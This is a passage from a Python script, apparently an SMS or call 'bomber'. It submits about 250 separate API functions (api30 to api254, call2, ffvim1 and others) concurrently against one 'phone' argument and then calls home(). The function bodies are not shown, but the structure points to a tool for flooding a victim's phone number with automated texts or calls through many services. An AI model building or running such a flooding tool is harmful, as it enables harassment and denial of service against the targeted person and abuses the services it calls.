    threading.submit(api30, phone)
    threading.submit(api31, phone)
    threading.submit(api32, phone)
    threading.submit(api33, phone)
    threading.submit(api34, phone)
    threading.submit(api35, phone)
    threading.submit(api36, phone)
    threading.submit(api37, phone)
    threading.submit(api38, phone)
    threading.submit(api39, phone)
    threading.submit(api40, phone)
    threading.submit(api41, phone)
    threading.submit(api42, phone)
    threading.submit(api43, phone)
    threading.submit(api44, phone)
    threading.submit(api45, phone)
    threading.submit(api46, phone)
    threading.submit(api47, phone)
    threading.submit(api48, phone)
    threading.submit(api49, phone)
    threading.submit(api50, phone)
    threading.submit(api51, phone)
    threading.submit(api52, phone)
    threading.submit(api53, phone)
    threading.submit(api54, phone)
    threading.submit(api55, phone)
    threading.submit(api56, phone)
    threading.submit(api57, phone)
    threading.submit(api58, phone)
    threading.submit(api59, phone)
    threading.submit(api60, phone)
    threading.submit(api61, phone)
    threading.submit(api62, phone)
    threading.submit(api63, phone)
    threading.submit(api64, phone)
    threading.submit(api65, phone)
    threading.submit(api66, phone)
    threading.submit(api67, phone)
    threading.submit(api68, phone)
    threading.submit(api69, phone)
    threading.submit(api70, phone)
    threading.submit(api71, phone)
    threading.submit(api72, phone)
    threading.submit(api73, phone)
    threading.submit(api74, phone)
    threading.submit(api75, phone)
    threading.submit(api76, phone)
    threading.submit(api77, phone)
    threading.submit(api78, phone)
    threading.submit(api79, phone)
    threading.submit(api80, phone)
    threading.submit(api81, phone)
    threading.submit(api82, phone)
    threading.submit(api83, phone)
    threading.submit(api84, phone)
    threading.submit(api85, phone)
    threading.submit(api86, phone)
    threading.submit(api87, phone)
    threading.submit(api88, phone)
    threading.submit(api89, phone)
    threading.submit(api90, phone)
    threading.submit(apiffvim, phone)
    threading.submit(api91, phone)
    threading.submit(api92, phone)
    threading.submit(api93, phone)
    threading.submit(api94, phone)
    threading.submit(api95, phone)
    threading.submit(api96, phone)
    threading.submit(api97, phone)
    threading.submit(call2, phone)
    threading.submit(api98, phone)
    threading.submit(api99, phone)
    threading.submit(api100, phone)
    threading.submit(api101, phone)
    threading.submit(api102, phone)
    threading.submit(api104, phone)
    threading.submit(api105, phone)
    threading.submit(api103, phone)
    threading.submit(api106, phone)
    threading.submit(api107, phone)
    threading.submit(api108, phone)
    threading.submit(api109, phone)
    threading.submit(api110, phone)
    threading.submit(api111, phone)
    threading.submit(api112, phone)
    threading.submit(api113, phone)
    threading.submit(ffvim1, phone)
    threading.submit(api115, phone)
    threading.submit(api116, phone)
    threading.submit(api116, phone)
    threading.submit(api117, phone)
    threading.submit(api118, phone)
    threading.submit(api119, phone)
    threading.submit(api120, phone)
    threading.submit(api121, phone)
    threading.submit(api122, phone)
    threading.submit(api123, phone)
    threading.submit(api124, phone)
    threading.submit(api125, phone)
    threading.submit(api126, phone)
    threading.submit(api127, phone)
    threading.submit(api128, phone)
    threading.submit(api129, phone)
    threading.submit(api132, phone)
    threading.submit(api132, phone)
    threading.submit(api133, phone)
    threading.submit(api134, phone)
    threading.submit(api135, phone)
    threading.submit(api136, phone)
    threading.submit(api137, phone)
    threading.submit(api138, phone)
    threading.submit(api195, phone)
    threading.submit(api140, phone)
    threading.submit(api141, phone)
    threading.submit(api121, phone)
    threading.submit(api142, phone)
    threading.submit(api143, phone)
    threading.submit(api196, phone)
    threading.submit(api145, phone)
    threading.submit(nektri, phone)
    threading.submit(e, phone)
    threading.submit(api146, phone)
    threading.submit(api147, phone)
    threading.submit(api148, phone)
    threading.submit(api149, phone)
    threading.submit(api150, phone)
    threading.submit(api151, phone)
    threading.submit(api152, phone)
    threading.submit(api153, phone)
    threading.submit(api154, phone)
    threading.submit(api155, phone)
    threading.submit(api156, phone)
    threading.submit(api156, phone)
    threading.submit(api156, phone)
    threading.submit(api156, phone)
    threading.submit(api197, phone)
    threading.submit(api157, phone)
    threading.submit(api158, phone)
    threading.submit(api159, phone)
    threading.submit(api160, phone)
    threading.submit(api161, phone)
    threading.submit(api162, phone)
    threading.submit(api163, phone)
    threading.submit(api164, phone)
    threading.submit(api165, phone)
    threading.submit(api166, phone)
    threading.submit(api166, phone)
    threading.submit(api166, phone)
    threading.submit(api167, phone)
    threading.submit(api166, phone)
    threading.submit(api168, phone)
    threading.submit(api169, phone)
    threading.submit(api170, phone)
    threading.submit(api171, phone)
    threading.submit(api172, phone)
    threading.submit(api173, phone)  
    threading.submit(api199, phone)
    threading.submit(api175, phone)
    threading.submit(api176, phone)
    threading.submit(api177,  phone)
    threading.submit(api178,  phone)
    threading.submit(api179,  phone)
    threading.submit(api180,  phone)
    threading.submit(api181,  phone)
    threading.submit(api182,  phone)
    threading.submit(api183,  phone)
    threading.submit(api184,  phone)
    threading.submit(api185,  phone)
    threading.submit(api186,  phone)
    threading.submit(api187,  phone)
    threading.submit(api189,  phone)
    threading.submit(api190,  phone)
    threading.submit(api191,  phone)
    threading.submit(api198,  phone)
    threading.submit(api193,  phone)
    threading.submit(api194,  phone)
    threading.submit(api200,  phone)
    threading.submit(api201,  phone)
    threading.submit(api202,  phone)
    threading.submit(api203,  phone)
    threading.submit(api204,  phone)
    threading.submit(api205,  phone)
    threading.submit(api206,  phone)
    threading.submit(api207,  phone)
    threading.submit(api208,  phone)
    threading.submit(api209,  phone)
    threading.submit(api210,  phone)
    threading.submit(api211,  phone)
    threading.submit(api213,  phone)
    threading.submit(api214,  phone)
    threading.submit(api215,  phone)
    threading.submit(api216,  phone)
    threading.submit(api217,  phone)
    threading.submit(api218,  phone)
    threading.submit(api219,  phone)
    threading.submit(api220,  phone)
    threading.submit(api221,  phone)
    threading.submit(api222,  phone)
    threading.submit(api223,  phone)
    threading.submit(api224,  phone)
    threading.submit(api225,  phone)
    threading.submit(api226,  phone)
    threading.submit(api227,  phone)
    threading.submit(api228,  phone)
    threading.submit(api229,  phone)
    threading.submit(api230,  phone)
    threading.submit(api231,  phone)
    threading.submit(api232,  phone)
    threading.submit(api233,  phone)
    threading.submit(api234,  phone)
    threading.submit(api235,  phone)
    threading.submit(api236,  phone)
    threading.submit(api237,  phone)
    threading.submit(api238,  phone)
    threading.submit(api239,  phone)
    threading.submit(api240,  phone)
    threading.submit(api241,  phone)
    threading.submit(api242,  phone)
    threading.submit(api243,  phone)
    threading.submit(api244,  phone)
    threading.submit(api245,  phone)
    threading.submit(api246,  phone)
    threading.submit(api247,  phone)
    threading.submit(api248,  phone)
    threading.submit(api249,  phone)
    threading.submit(api250,  phone)
    threading.submit(api251,  phone)
    threading.submit(api252,  phone)
    threading.submit(api253,  phone)
    threading.submit(api254,  phone)
    
    
    
home()
